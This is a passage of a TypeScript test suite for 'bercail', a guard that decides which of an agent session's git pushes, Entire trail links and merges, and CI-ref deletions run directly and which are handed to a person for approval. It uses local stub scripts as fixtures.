    block: true,
    reason: expect.stringMatching(/^Force-push is blocked/),
  });
  expect(desk.confirm).not.toHaveBeenCalled();
});

test("Shep's lease pushes of a desk's restacked stack go to one card per branch, each pinned to its heads; another stack's is refused", async () => {
  const shep = session("shep", (args) => {
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  const { worktree, old, head, push } = stacked(stackShapes["gh stack's catalog"]);
  for (const branch of ["base", "mid", "top"] as const)
    expect(await shep.bash(push(branch)), branch).toMatchObject({
      block: true,
      reason: expect.stringMatching(/^Handed off, not run: the person answers this force-with-lease push of /),
    });
  const tickets = readdirSync(asks())
    .filter((n) => n.endsWith(".json"))
    .map((n) => JSON.parse(readFileSync(join(asks(), n), "utf8")));
  const pinned = (branch: "base" | "mid" | "top") => ({
    command: push(branch),
    op: { kind: "push", dir: worktree, remote: "origin" },
    facts: {
      kind: "push",
      dir: worktree,
      url: origin,
      refspecs: [`${head[branch]}:refs/heads/${branch}`],
      lease: { ref: `refs/heads/${branch}`, old: old[branch] },
    },
  });
  expect(tickets.map((t) => t.facts?.lease?.ref).toSorted((a, b) => String(a).localeCompare(String(b)))).toStrictEqual([
    "refs/heads/base",
    "refs/heads/mid",
    "refs/heads/top",
  ]);
  for (const ticket of tickets) expect(ticket).toMatchObject(pinned(ticket.facts.lease.ref.slice(11)));
  expect(await shep.bash(push("other"))).toMatchObject({
    block: true,
    reason: expect.stringMatching(/no desk's/),
  });
  expect(readdirSync(asks()).filter((n) => n.endsWith(".json"))).toHaveLength(3);
  expect(shep.confirm).not.toHaveBeenCalled();
});

test.each([
  [
    "a ticket it cannot write",
    () => writeFileSync(join(dir, "state/bercail/guard-asks"), ""),
    () => ({ code: 0 }),
    /could not write its ticket/,
  ],
  [
    "a worker hc cannot start",
    () => {},
    () => ({ code: 1, stderr: "no server\n" }),
    /hc could not start guard-ask-[0-9a-f]{12}: no server/,
  ],
  [
    "a worker that never says it started",
    () => {},
    () => ({ code: 0 }),
    /guard-ask-[0-9a-f]{12} did not start within 0 s/,
  ],
])("%s is refused, and a late worker finds its ticket void", async (_name, setup, hc, why) => {
  vi.stubEnv("BERCAIL_GUARD_ASK_WAIT_MS", "300");
  mkdirSync(join(dir, "state/bercail"), { recursive: true });
  setup();
  const shep = session("shep", hc);
  const got = await shep.bash(`git -C ${repo} push origin feature`);
  expect(got).toMatchObject({ block: true, reason: expect.stringMatching(why) });
  expect(got?.reason).toMatch(/Shep's session never waits on a confirm/);
  for (const name of existsSync(asks()) && statSync(asks()).isDirectory() ? readdirSync(asks()) : [])
    if (name.endsWith(".json")) expect(markStart(name.slice(0, -5), "started")).toBe("void");
  expect(shep.confirm).not.toHaveBeenCalled();
});

// Each spelling gets its own answer: one answer approves one push. Quoted is how
// PowerShell needs it; the tag is a release's push of its tag object.
test.each([
  ["a commit", (head: string) => `${head}^{commit}:refs/heads/main`],
  ["a commit in single quotes", (head: string) => `'${head}^{commit}:refs/heads/main'`],
  ["a tag object in single quotes", (_head: string, tag: string) => `'${tag}^{tag}:refs/tags/v9.0.0'`],
])("a push the person's answer approves runs in Shep's session with no handoff: %s", async (_name, spec) => {
  approve = "Q7@1";
  try {
    // No git variable of Shep's own, which bash would read and the guard's reads drop.
    vi.stubEnv("GIT_CONFIG_NOSYSTEM", undefined);
    const shep = session("shep");
    const head = git("rev-parse", "HEAD");
    git("tag", "-a", "-m", "v9.0.0", "v9.0.0", head);
    const tag = git("rev-parse", "refs/tags/v9.0.0");
    expect(await shep.bash(`git -C ${repo} push origin ${spec(head, tag)}`)).toBeUndefined();
    // To the URL the card showed, with the refspec as Shep wrote it.
    expect(shep.ran.command).toMatch(
      /GIT_CONFIG_KEY_2=url\.\/srv\/app\.git\.insteadOf GIT_CONFIG_VALUE_2=(bercail-push-[0-9a-f]{16}) \S+ -C \S+ push --no-follow-tags --recurse-submodules=check \1 '[0-9a-f]{40}\^\{(commit|tag)\}:refs\//,
    );
    expect(shep.exec.mock.calls.some(([cmd]) => cmd === "hc")).toBe(false);
    expect(existsSync(asks())).toBe(false);
  } finally {
    approve = null;
  }
});

// bercail-p6g3a: the guard dropped why no answer approved a push, so its second card had no reason.
test("a push no answer approves goes to a card, and the handoff and the log say why", async () => {
  vi.stubEnv("GIT_CONFIG_NOSYSTEM", undefined);
  const shep = session("shep", (args) => {
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  const push = `git -C ${repo} push origin '${git("rev-parse", "HEAD")}^{commit}:refs/heads/main'`;
  const world = shep.exec.getMockImplementation()!;
  const lookups = () => shep.exec.mock.calls.filter(([, args]) => args[1] === "question").length;
  const approved = JSON.stringify({ approved: "Q7@1", url: "/srv/app.git" });
  const says = (result: object) =>
    shep.exec.mockImplementation(async (cmd, args) =>
      args[1] === "question" ? { code: 0, stdout: "", stderr: "", ...result } : world(cmd, args),
    );
  const expectWhy = async (why: string, options = {}) => {
    expect((await shep.bash(push, options))?.reason).toMatch(/^Handed off, not run: /);
    expect(handoffLog().at(-1)?.split("report it then.")[1]).toBe(` No answer approved this push: ${why}.`);
  };
  for (const [result, why] of [
    [
      { stdout: JSON.stringify({ approved: null, reason: "Q7@1 changed since it was answered: HEAD changed" }) },
      "Q7@1 changed since it was answered: HEAD changed",
    ],
    [
      { stdout: JSON.stringify({ approved: null, reason: "Q7@1 approves a push to https://me:pw@host/x" }) },
      "Q7@1 approves a push to https://***@host/x",
    ],
    [
      { code: 1, stderr: "questions.json is locked\n    at main" },
      "bercail shep question push-approval failed: questions.json is locked",
    ],
    [{ code: 1, stdout: approved }, "bercail shep question push-approval failed: exit 1"],
    [{ killed: true }, "bercail shep question push-approval was stopped, or gave no answer in 30 s"],
    [{ stdout: "not json" }, "bercail shep question push-approval gave no answer the guard can read"],
    [{ stdout: "null" }, "bercail shep question push-approval gave no answer the guard can read"],
  ] as const) {
    says(result);
    await expectWhy(why);
  }
  // Each of these is found before the lookup, which would spend the answer.
  const before = lookups();
  says({ stdout: approved });
  await expectWhy(
    "it was one of 2 tool calls in its message, and the guard asks about a bash call beside it; send it alone",
    { siblings: [`git -C ${repo} push origin feature`] },
  );
  await expectWhy(
    "it was one of 2 tool calls in its message, and the guard refuses a bash call beside it; send it alone",
    { siblings: [`git -C ${repo} push --force origin feature`] },
  );
  await expectWhy("the guard saw no end of the message that holds this tool call", { ended: false });
  vi.stubEnv("GIT_CONFIG_COUNT", "0");
  await expectWhy("Shep's environment sets GIT_CONFIG_COUNT, which bash would read and the guard's reads drop");
  vi.stubEnv("GIT_CONFIG_COUNT", undefined);
  expect(lookups()).toBe(before);
  // Alone, that answer runs it.
  expect(await shep.bash(push)).toBeUndefined();
});

test("a trail link defaults only with the entire the guard reads with, and its reading names the repo's ID and URL", async () => {
  const read = world(entireUrl, { ...viewed("/et/acme/app", true), ...linkedTrail() });
  vi.stubEnv("ENTIRE_BIN", undefined);
  expect(await guardDefault(link("--branch", "b"), read)).toStrictEqual({
    defaults: true,
    why: `it links a branch in the private Entire repo et/acme/app (01REPO, ${entireUrl})`,
  });
  // A retry key counts only where shep_may_run lists the link, not for a card's deadline (bercail-ymcc).
  const retry = link("--branch", "b", "--idempotency-key", "3c5e29f9-bfa1-4a01-b7ce-9b65bdbaedde");
  expect(await guardDefault(retry, read)).toMatchObject({ defaults: false });
  vi.stubEnv("ENTIRE_BIN", "/opt/entire");
  expect(await guardDefault(link("--branch", "b"), read)).toMatchObject({ defaults: false });
});

// bercail-m02e: lesentiel trail 127 kept changes 106 and 109 open after Shep linked a new branch for
// each rebase, since Entire never unlinks a change. Such a link goes to a card that never defaults.
test("a trail link that opens a second change of this repo on its trail waits for the person", async () => {
  vi.stubEnv("ENTIRE_BIN", undefined);
  const policy = {
    "bercail policy show --json /r": JSON.stringify({
      policy: { merge_reversible: true, shep_may_run: ["trail link"] },
      entire: false,
    }),
  };
  const read = (changes?: Record<string, unknown>[]) =>
    world(entireUrl, { ...policy, ...viewed("/et/acme/app", true), ...linkedTrail(changes) });
  const open = { repository: "app", number: 106, branch: "better-auth", status: "open" };
  const why =
    "trail 87 already has app/106 on better-auth open in this repo: linking better-auth-2 opens another change, and Entire never unlinks the old one. Push the job's work to that change's branch instead (merge the trunk in, or a restack's lease push)";
  const relink = link("--branch", "better-auth-2");
  expect(await guardDefault(relink, read([open]))).toStrictEqual({ defaults: false, why });
  expect(await withoutCard(relink, read([open]))).toStrictEqual({ run: false, why });
  // Its own branch again, a change that merged or closed, or another repo's change: no second change here.
  for (const changes of [
    [{ ...open, branch: "better-auth-2" }],
    [
      { ...open, status: "merged" },
      { ...open, status: "closed" },
    ],
    [{ ...open, repository: "web" }],
    undefined,
  ]) {
    expect(await guardDefault(relink, read(changes)), JSON.stringify(changes)).toMatchObject({ defaults: true });
    expect(await withoutCard(relink, read(changes)), JSON.stringify(changes)).toMatchObject({ run: true });
  }
  // A trail it cannot read waits.
  const unread = world(entireUrl, { ...policy, ...viewed("/et/acme/app", true) });
  expect(await withoutCard(relink, unread)).toMatchObject({
    run: false,
    why: expect.stringContaining("could not read"),
  });
});

test("where its repo's trusted policy lists it in shep_may_run, Shep's link and merge run with no card while it reads private, and its cleanup always", async () => {
  const url = "entire://aws-us-east-2.entire.io/et/acme/app";
  publishBranches();
  git("remote", "set-url", "origin", url);
  const worktree = join(dir, "repo.topic");
  git("worktree", "add", "-q", worktree, "feature");
  const bin = join(dir, "bin");
  // Entire's git remote helper, here serving the local origin: a job merge reads its base there.
  writeFileSync(
    join(bin, "git-remote-entire"),
    `#!/bin/sh\nwhile read -r line; do case "$line" in\n` +
      `capabilities) printf 'connect\\n\\n' ;;\n` +
      `"connect "*) printf '\\n'; exec git "\${line#connect git-}" '${origin}' ;;\n` +
      `*) exit 1 ;;\nesac; done\n`,
    { mode: 0o755 },
  );
  // bercail policy show and entire, as this repo's would answer; entire on PATH, as the link runs it.
  let mayRun = ["cleanup", "trail link", "trail merge"];
  let isPrivate = true;
  const policy = () => JSON.stringify({ policy: { push: "branch", shep_may_run: mayRun }, entire: false });
  writeFileSync(join(bin, "bercail"), `#!/bin/sh\ncat '${dir}/policy.json'\n`, { mode: 0o755 });
  writeFileSync(
    join(bin, "entire"),
    `#!/bin/sh\n[ "$1" = repo ] && exec cat '${dir}/repo.json'\n[ "$2" = stack ] && exec cat '${dir}/stack.json'\ncat '${dir}/trail.json'\n`,
    { mode: 0o755 },
  );
  const world = () => {
    writeFileSync(join(dir, "policy.json"), policy());
    writeFileSync(
      join(dir, "repo.json"),
      JSON.stringify({ repo: "/et/acme/app", private: isPrivate, repoId: "01REPO" }),
    );
    writeFileSync(
      join(dir, "trail.json"),
      JSON.stringify({
        id: "01TRAIL",
        number: 41,
        project: { reference: { forge: "et", project: "acme" } },
        changes: [change(7)],
      }),
    );
  };
  world();
  vi.stubEnv("BERCAIL_BIN", join(bin, "bercail"));
  vi.stubEnv("ENTIRE_BIN", undefined);
  vi.stubEnv("PATH", `${bin}:${process.env.PATH}`);
  // No git variable of Shep's own, which bash would read and the guard's reads drop.
  vi.stubEnv("GIT_CONFIG_NOSYSTEM", undefined);
  const shep = session("shep");
  // bercail-ymcc: the second link is the retry entire trail link prints when the first fails.
  const key = "3c5e29f9-bfa1-4a01-b7ce-9b65bdbaedde";
  const commands = [
    `cd ${repo} && entire trail link 41 --branch feature --no-auto-merge`,
    `cd ${repo} && entire trail link 41 --branch feature --idempotency-key ${key} --no-auto-merge`,
    `bercail job merge trail:41 --repo ${repo}`,
    `bercail cleanup ${worktree}`,
  ];
  // What runs is the argv a card's worker would run, in its folder, never Shep's words, with
  // the program by the path the guard's reads found it at.
  const runs = [
    `cd ${repo} && GIT_TERMINAL_PROMPT=0 ${join(bin, "entire")} trail link 41 --branch feature --no-auto-merge`,
    `cd ${repo} && GIT_TERMINAL_PROMPT=0 ${join(bin, "entire")} trail link 41 --branch feature --idempotency-key ${key} --no-auto-merge`,
    `cd ${repo} && GIT_TERMINAL_PROMPT=0 ${join(bin, "bercail")} job merge trail:41 --change app/7 --repo ${repo}`,
    `cd / && GIT_TERMINAL_PROMPT=0 ${join(bin, "bercail")} cleanup ${worktree}`,
  ];
  for (const [i, command] of commands.entries()) {
    expect(await shep.bash(command), command).toBeUndefined();
    expect(shep.ran.command).toBe(runs[i]);
  }
  // bercail-i1ij: a link that takes the repository's auto-merge default is refused, card or not.
  expect(await shep.bash(`cd ${repo} && entire trail link 41 --branch feature`)).toStrictEqual({
    block: true,
    reason: expect.stringMatching(/^A trail create or link that makes a change needs --no-auto-merge/),
  });
  // A path that is named bercail gets the same argv: the one the guard read with.
  expect(await shep.bash(`/tmp/x/bercail cleanup ${worktree}`)).toBeUndefined();
  expect(shep.ran.command).toBe(runs[3]);
  expect(shep.exec.mock.calls.some(([cmd]) => cmd === "hc")).toBe(false);
  expect(existsSync(asks())).toBe(false);
  const log = readFileSync(join(dir, "state/bercail/guard-approvals.jsonl"), "utf8");
  expect(log).toContain(
    'lists \\"trail link\\" in shep_may_run, and it links a branch in the private Entire repo et/acme/app',
  );
  const retried = log
    .trim()
    .split("\n")
    .map((line) => JSON.parse(line))
    .find((entry) => entry.command.includes(`--idempotency-key ${key}`));
  expect(retried.approved.join("\n")).toContain('lists "trail link" in shep_may_run');
  // Not listed, public, or a link with no --branch: each goes to a card, which says why.
  const missed = (why: string) => ({
    block: true,
    reason: expect.stringContaining(`shep_may_run did not apply: ${why}`),
  });
  for (const [change, why] of [
    [() => (mayRun = ["cleanup"]), `the trusted policy that ${repo} reads does not list "trail link" in shep_may_run`],
    [() => ((mayRun = ["trail link"]), (isPrivate = false)), "the Entire repo et/acme/app is public"],
  ] as const) {
    change();
    world();
    expect(await shep.bash(commands[0]), JSON.stringify(mayRun)).toMatchObject(missed(why));
  }
  // A cleanup is local and publishes nothing, so it runs in a public repo too (bercail-n664q).
  mayRun = ["cleanup"];
  world();
  expect(await shep.bash(commands[3])).toBeUndefined();
  expect(shep.ran.command).toBe(runs[3]);
  mayRun = ["cleanup", "trail link", "trail merge"];
  isPrivate = true;
  world();
  // Only the UUID Entire prints is a retry key: anything else, or a second one, goes to a card.
  const retry = `--branch feature --idempotency-key`;
  for (const flags of [
    "",
    `${retry} land:Q1@3`,
    `${retry} ${key.toUpperCase()}`,
    `${retry} ${key} --idempotency-key ${key}`,
  ])
    expect(await shep.bash(`cd ${repo} && entire trail link 41 ${flags} --no-auto-merge`), flags).toMatchObject(
      missed("its trail link is only"),
    );
  vi.stubEnv("GIT_CONFIG_GLOBAL", join(dir, "other.gitconfig"));
  expect(await shep.bash(commands[0])).toMatchObject(missed("Shep's environment sets GIT_CONFIG_GLOBAL"));
  vi.stubEnv("GIT_CONFIG_GLOBAL", undefined);
  // A relative PATH folder could hold another entire for bash than for the guard's reads.
  const path = process.env.PATH;
  for (const unsafe of [`bin:${path}`, `:${path}`, `${path}::/usr/bin`]) {
    vi.stubEnv("PATH", unsafe);
    expect(await shep.bash(commands[0]), unsafe).toMatchObject(missed("Shep's PATH has a folder that is not absolute"));
  }
  vi.stubEnv("PATH", path);
  // The opt-in itself still holds.
  expect(await shep.bash(commands[0])).toBeUndefined();
  // A job merge that Entire widens to the trails beneath it in its stack, or whose stack it
  // cannot read, goes to a card: the opt-in named one trail.
  stack({
    base: "main",
    position: 3,
    pull_requests: [{ trail_number: 5 }, { trail_number: 6 }, { trail_number: 7, current: true }],
  });
  expect(await shep.bash(commands[2])).toMatchObject(
    missed("Entire merges app/7 with the trails beneath it in its stack (app/5, app/6)"),
  );
  // Unavailable, or a list that leaves out what is beneath the change's position.
  for (const answer of [
    { stack: null, unavailable: true },
    { stack: { base: "main", position: 2, pull_requests: [{ trail_number: 7, current: true }] } },
  ]) {
    writeFileSync(join(dir, "stack.json"), JSON.stringify(answer));
    expect(await shep.bash(commands[2])).toMatchObject(
      missed("the stack of app/7 could not be read (entire trail stack)"),
    );
  }
  // At the bottom of its stack it takes no other trail.
  stack({ base: "main", position: 1, pull_requests: [{ trail_number: 7, current: true }, { trail_number: 8 }] });
  expect(await shep.bash(commands[2])).toBeUndefined();
  expect(shep.ran.command).toBe(runs[2]);
  // A bare entire trail merge is not a trail job's merge, which checks the job and closes it.
  // Its origin is read as git reads it, here rewritten to the local one.
  git("config", `url.${origin}.insteadOf`, url);
  publishBranches();
  expect(await shep.bash(`cd ${repo} && entire trail merge 41`)).toMatchObject({ block: true });
  // And with an origin on this machine, which the guard reads as neither private nor public.
  git("remote", "set-url", "origin", origin);
  expect(await shep.bash(`bercail cleanup ${worktree}`)).toBeUndefined();
  expect(shep.ran.command).toBe(runs[3]);
  expect(shep.exec.mock.calls.filter(([cmd]) => cmd === "hc")).toHaveLength(14);
});

// bercail-c2ij: Shep's links in Lesentiel went to cards with no word of why. The issue's
// command and origin, with Lesentiel's shep_may_run; push = ask is the push rule here, so
// only the opt-in can skip the card.
function lesentiel(policyOf: (folder: string) => unknown) {
  const url = "entire://aws-us-east-2.entire.io/et/lesentiel/lesentiel";
  git("remote", "set-url", "origin", url);
  git("branch", "glkvm-takeover-results");
  const bin = join(dir, "bin");
  const policies = join(dir, "policies");
  mkdirSync(policies);
  writeFileSync(join(bin, "bercail"), `#!/bin/sh\ncat "${policies}/$(printf %s "$4" | tr / _)"\n`, { mode: 0o755 });
  const world = (...folders: string[]) => {
    for (const folder of folders)
      writeFileSync(join(policies, folder.replaceAll("/", "_")), JSON.stringify(policyOf(folder)));
  };
  writeFileSync(
    join(bin, "entire"),
    `#!/bin/sh\n[ "$1 $2 $3" = "repo view ${url}" ] && exec echo '{"repo":"/et/lesentiel/lesentiel","private":true,"repoId":"01M7BX"}'\n` +
      `[ "$1 $2 $3" = "trail show 109" ] && echo '{"project":{"reference":{"forge":"et","project":"lesentiel"}}}'\n`,
    { mode: 0o755 },
  );
  vi.stubEnv("BERCAIL_BIN", join(bin, "bercail"));
  vi.stubEnv("ENTIRE_BIN", undefined);
  vi.stubEnv("PATH", `${bin}:${process.env.PATH}`);
  vi.stubEnv("GIT_CONFIG_NOSYSTEM", undefined);
  // hc starts the card's worker, which says it started.
  const shep = session("shep", (args) => {
    markStart(args.at(-1)!, "started");
    return { code: 0 };
  });
  return { bin, shep, world };
}
const handedOff = (why: string) => ({
  block: true,
  reason: expect.stringMatching(
    new RegExp(
      `^Handed off, not run: .* shep_may_run did not apply: ${why.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}\\.$`,
    ),
  ),
});
const handoffLog = () =>
  readFileSync(join(dir, "state/bercail/guard-warnings.jsonl"), "utf8")
    .trim()
    .split("\n")
    .map((line) => JSON.parse(line))
    .filter((entry) => entry.kind === "handoff")
    .map((entry) => entry.reasons.join(" "));

test("a lone shep_may_run link skips the card; a link beside a call the guard asks about, or not listed, goes to one that says why", async () => {
  let mayRun = ["cleanup", "trail link", "trail merge"];
  const { bin, shep, world } = lesentiel(() => ({ policy: { shep_may_run: mayRun }, entire: true }));
  world(repo);
  const command = `cd ${repo} && entire trail link 109 --branch glkvm-takeover-results --no-auto-merge`;
  expect(await shep.bash(command)).toBeUndefined();
  expect(shep.ran.command).toBe(
    `cd ${repo} && GIT_TERMINAL_PROMPT=0 ${join(bin, "entire")} trail link 109 --branch glkvm-takeover-results --no-auto-merge`,
  );
  const why =
    "it was one of 2 tool calls in its message, and the guard asks about a bash call beside it; send it alone";
  expect(await shep.bash(command, { siblings: [`git -C ${repo} push origin feature`] })).toMatchObject(handedOff(why));
  // A call Pi checks with no message_end before it cannot be told alone.
  const unseen = "the guard saw no end of the message that holds this tool call";
  expect(await shep.bash(command, { ended: false })).toMatchObject(handedOff(unseen));
  mayRun = ["cleanup"];
  world(repo);
  const unlisted = `the trusted policy that ${repo} reads does not list "trail link" in shep_may_run`;
  expect(await shep.bash(command)).toMatchObject(handedOff(unlisted));
  // An ask that shep_may_run cannot name says nothing of it.
  expect((await shep.bash(`git -C ${repo} push origin feature`))?.reason).toMatch(
    /^Handed off, not run: (?!.*shep_may_run)/,
  );
  const log = handoffLog();
  expect(log).toHaveLength(4);
  expect(log.slice(0, 3).map((line) => line.split("shep_may_run did not apply: ")[1])).toStrictEqual(
    [why, unseen, unlisted].map((reason) => `${reason}.`),
  );
});

// bercail-0zm3p: 164 cards in a week, each to delete a CI ref whose commit the trunk held.
// The issue's repo: Entire on, push = main, an origin on this machine in place of GitHub.
function landRepo(mayRun = ["land ref delete"], push = "main") {
  const { shep, world } = lesentiel(() => ({ policy: { push, shep_may_run: mayRun }, entire: true }));
  world(repo);
  git("remote", "set-url", "origin", origin);
  return { shep, ...landed() };
}
const cards = (shep: ReturnType<typeof session>) => shep.exec.mock.calls.filter(([cmd]) => cmd === "hc").length;

test("where the trusted policy lists land ref delete, Shep's delete of a landed CI ref runs leased with no card and a warning", async () => {
  const { shep, sha, ref } = landRepo();
  expect(await shep.bash(landDelete(ref, sha))).toBeUndefined();
  expect(shep.ran.command).toMatch(
    new RegExp(
      `^cd ${repo} && GIT_TERMINAL_PROMPT=0 /\\S+ -C ${repo} push --no-follow-tags --recurse-submodules=no --force-with-lease=${ref}:${sha} ${origin} :${ref}$`,
    ),
  );
  expect(cards(shep)).toBe(0);
  expect(readFileSync(join(dir, "state/bercail/guard-warnings.jsonl"), "utf8")).toContain(
    'lists \\"land ref delete\\" in shep_may_run, and each ref it deletes is land\'s own, at a commit on the default branch of',
  );
  execFileSync("bash", ["-c", shep.ran.command], { stdio: "pipe" });
  expect(onOrigin(ref)).toBe("");
  expect(onOrigin("refs/heads/main")).toBe(sha);
});

test("a listed land ref delete runs with no card for a commit whose change the trunk made again", async () => {
  const { shep } = landRepo();
  const { sha, ref } = superseded("a\n", "a\n");
  expect(await shep.bash(landDelete(ref, sha))).toBeUndefined();
  expect(cards(shep)).toBe(0);
});

// Each delete is one change away from the one that runs with no card.
test.each([
  ["a repo that does not list it", ["cleanup"], "main", () => {}, /does not list "land ref delete" in shep_may_run/],
  ["Entire on where pushes ask", undefined, "ask", () => {}, /the repo's trusted policy asks before a push/],
  [
    "a ref not named for its commit",
    undefined,
    "main",
    ({ sha }: { sha: string }) => {
      const other = "refs/heads/bercail-land/feature/kept";
      git("push", "-q", "origin", `${sha}:${other}`);
      return landDelete(other, sha);
    },
    /not land's own bercail-land\/<branch>\/<its commit>/,
  ],
  [
    "another remote",
    undefined,
    "main",
    ({ sha, ref }: { sha: string; ref: string }) => {
      const fork = join(dir, "fork.git");
      execFileSync("git", ["clone", "-q", "--mirror", origin, fork]);
      git("remote", "add", "fork", fork);
      return landDelete(ref, sha).replace(" origin ", " fork ");
    },
    /it deletes on \S+fork\.git, not this repo's origin/,
  ],
] as const)("a landed CI ref delete with %s goes to a card that says why", async (_name, list, push, change, why) => {
  const { shep, sha, ref } = landRepo(list && [...list], push);
  const command = change({ sha, ref }) || landDelete(ref, sha);
  const got = await shep.bash(command);
  expect(got?.reason).toMatch(/^Handed off, not run: .* shep_may_run did not apply: /);
  expect(got?.reason).toMatch(why);
  expect(shep.ran.command).toBe(command);
  expect(cards(shep)).toBe(1);
});

// bercail-1vsg9: the backlog of land refs, in one command. hc answers with the waits `waiting`
// names by their commit; bercail policy show, with the policy of landRepo.
const waiting = (...shas: string[]) =>
  writeFileSync(
    join(dir, "bin/hc"),
    `#!/bin/sh\ncase "$*" in\n${shas.map((sha) => `*bercail.land=wait*bercail.land_head=${sha}*) echo '{"terminals":[{"address":"t7"}]}' ;;\n`).join("")}*) echo '{"terminals":[]}' ;;\nesac\n`,
    { mode: 0o755 },
  );
const short = (ref: string) => ref.slice("refs/heads/bercail-land/".length);

test("a sweep deletes the land refs whose commit or change the trunk has, and keeps and names each other one", async () => {
  const { sha, ref } = landRepo();
  const again = superseded("a\n", "a\n");
  const push = (name: string, commit: string) => {
    git("push", "-q", "origin", `${commit}:refs/heads/bercail-land/${name}`);
    return name;
  };
  const lost = git("commit-tree", "HEAD^{tree}", "-p", "HEAD", "-m", "never landed");
  const live = git("rev-parse", "HEAD");
  push(`lost/${lost}`, lost);
  push("feature/kept", sha);
  push(`a+b/${sha}`, sha);
  push(`live/${live}`, live);
  git("push", "-q", "origin", `${sha}:refs/heads/feature`);
  waiting(live);
  const { deletes, kept, argv, cwd } = await landSweep(repo);
  expect(deletes.map((d) => d.ref).toSorted()).toStrictEqual([ref, again.ref].toSorted());
  expect(Object.fromEntries(kept.map((k) => [short(k.ref), k.why]))).toStrictEqual({
    [`lost/${lost}`]: expect.stringMatching(/^its commit is not on refs\/heads\/main of .*, and no commit there makes/),
    "feature/kept": expect.stringMatching(/not land's own/),
    [`a+b/${sha}`]: "its name is not one the guard's delete can name",
    [`live/${live}`]: "its land still waits on CI in hc terminal t7",
  });
  // One moved after the check keeps its new commit; the other still goes, and nothing else does.
  git("push", "-q", "--force", "origin", `${lost}:${ref}`);
  expect(() => execFileSync(argv[0], argv.slice(1), { cwd, stdio: "pipe" })).toThrow(/stale info/);
  expect(onOrigin(ref)).toBe(lost);
  expect(onOrigin(again.ref)).toBe("");
  for (const name of [`bercail-land/lost/${lost}`, "bercail-land/feature/kept", `bercail-land/live/${live}`, "feature"])
    expect(onOrigin(`refs/heads/${name}`), name).not.toBe("");
});

test("a sweep keeps every ref where origin pushes to another remote than it fetches from", async () => {
  const { ref } = landRepo();
  waiting();
  const fork = join(dir, "fork.git");
  execFileSync("git", ["clone", "-q", "--mirror", origin, fork]);
  git("remote", "set-url", "--push", "origin", fork);
  expect(await landSweep(repo)).toMatchObject({
    deletes: [],
    kept: [{ ref, why: expect.stringMatching(/origin is not one URL/) }],
  });
});

const suite = (over: Record<string, unknown>) => ({ app: { slug: "github-actions" }, status: "completed", ...over });
test.each([
  ["whose CI passed", (branch: string) => [suite({ head_branch: branch })], null],
  [
    "whose commit's CI runs on the trunk only",
    (branch: string) => [suite({ head_branch: branch }), suite({ head_branch: "main", status: "in_progress" })],
    null,
  ],
  [
    "another app's check suite never starts on",
    (branch: string) => [suite({ head_branch: branch, app: { slug: "render" }, status: "queued" })],
    null,
  ],
  [
    "whose CI is queued",
    (branch: string) => [suite({ head_branch: branch, status: "queued" })],
    /^its CI still runs on GitHub$/,
  ],
  ["whose check suites GitHub cuts short", () => ({ total_count: 101, check_suites: [] }), /did not list all/],
  ["whose CI gh cannot read", () => undefined, /could not be checked \(gh down\)/],
] as const)("a sweep of a GitHub origin: a landed ref %s", async (_name, answer, why) => {
  const { sha, ref } = landRepo();
  waiting();
  const url = "https://github.com/acme/app.git";
  git("remote", "set-url", "origin", url);
  const read: Read = (command, args, cwd, env) => {
    if (command !== "gh")
      return readOut(
        command,
        args.map((arg) => (arg === url ? origin : arg)),
        cwd,
        env,
      );
    expect(args.join(" ")).toBe(`api --hostname github.com repos/acme/app/commits/${sha}/check-suites?per_page=100`);
    const got = answer(ref.slice("refs/heads/".length));
    if (!got) return Promise.reject(new Error("gh down"));
    return Promise.resolve(JSON.stringify("length" in got ? { total_count: got.length, check_suites: got } : got));
  };
  const { deletes, kept } = await landSweep(repo, read);
  if (why) expect([deletes, kept]).toStrictEqual([[], [{ ref, why: expect.stringMatching(why) }]]);
  else expect([deletes, kept]).toStrictEqual([[{ ref, old: sha }], []]);
});

test("a sweep keeps a landed ref when hc cannot say whether its land still waits", async () => {
  const { ref } = landRepo();
  writeFileSync(join(dir, "bin/hc"), "#!/bin/sh\necho 'no core' >&2\nexit 1\n", { mode: 0o755 });
  expect(await landSweep(repo)).toMatchObject({
    deletes: [],
    kept: [{ ref, why: expect.stringMatching(/could not be checked .*no core/) }],
  });
});

test("where the trusted policy lists land ref delete, Shep's sweep runs with no card on the checkout it names; elsewhere it goes to one", async () => {
  const { shep } = landRepo();
  expect(await shep.bash(`bercail land sweep ${repo}`)).toBeUndefined();
  expect(shep.ran.command).toBe(`cd ${repo} && GIT_TERMINAL_PROMPT=0 ${join(dir, "bin/bercail")} land sweep ${repo}`);
  expect(readFileSync(join(dir, "state/bercail/guard-warnings.jsonl"), "utf8")).toContain(
    'lists \\"land ref delete\\" in shep_may_run, and the sweep deletes on',
  );
  expect(await shep.bash(`bercail land sweep --dry-run ${repo}`)).toBeUndefined();
  expect(cards(shep)).toBe(0);
  mkdirSync(join(repo, "sub"));
  expect((await shep.bash(`bercail land sweep ${repo}/sub`))?.reason).toMatch(/sub is not the checkout's top folder/);
  expect((await shep.bash(`bercail land sweep ${repo} ${repo}`))?.reason).toMatch(
    /handed off only as bercail land sweep/,
  );
  expect((await shep.bash(`bercail guard land-sweep ${repo}`))?.reason).toMatch(/are the guard's/);
  expect(cards(shep)).toBe(0);
  writeFileSync(join(dir, "policies", repo.replaceAll("/", "_")), JSON.stringify({ policy: { shep_may_run: [] } }));
  expect((await shep.bash(`bercail land sweep ${repo}`))?.reason).toMatch(
    /^Handed off, not run: .*command bercail land sweep .* does not list "land ref delete" in shep_may_run\.$/,
  );
  expect(cards(shep)).toBe(1);
  expect((await session("").bash(`bercail land sweep ${repo}`))?.reason).toMatch(/is Shep's/);
});

test("a delete of two landed CI refs goes to a card: the opt-in names the one ref a ready land event prints", async () => {
  const { shep, sha, ref } = landRepo();
  const other = `refs/heads/bercail-land/other/${sha}`;
  git("push", "-q", "origin", `${sha}:${other}`);
  const both = `git -C ${repo} push --force-with-lease=${ref}:${sha} --force-with-lease=${other}:${sha} origin :${ref} :${other}`;
  expect((await shep.bash(both))?.reason).toMatch(
    /^Handed off, not run: .* shep_may_run did not apply: shep_may_run names no such operation\.$/,
  );
  expect(shep.ran.command).toBe(both);
  expect(cards(shep)).toBe(1);
});

test.each([
  [
    "a commit the trunk does not have",
    ({ sha, ref }: { sha: string; ref: string }) => {
      git("push", "-q", "--force", "origin", `${sha}~1:refs/heads/main`);
      return landDelete(ref, sha);
    },
    /is not on refs\/heads\/main of .*, so deleting the ref could lose it/,
  ],
